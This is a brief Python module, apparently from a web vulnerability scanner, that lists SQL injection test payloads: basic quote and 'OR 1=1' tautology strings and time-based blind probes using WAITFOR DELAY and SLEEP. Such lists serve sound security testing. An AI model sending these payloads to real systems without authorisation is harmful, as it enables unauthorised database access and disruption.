from __future__ import annotations

SQLI_BASIC = [
    "'",
    "\"",
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "' OR 1=1--",
    "\" OR 1=1--",
]

SQLI_TIME_BASED = [
    "'; WAITFOR DELAY '0:0:2'--",
    "' OR SLEEP(2)--",
]
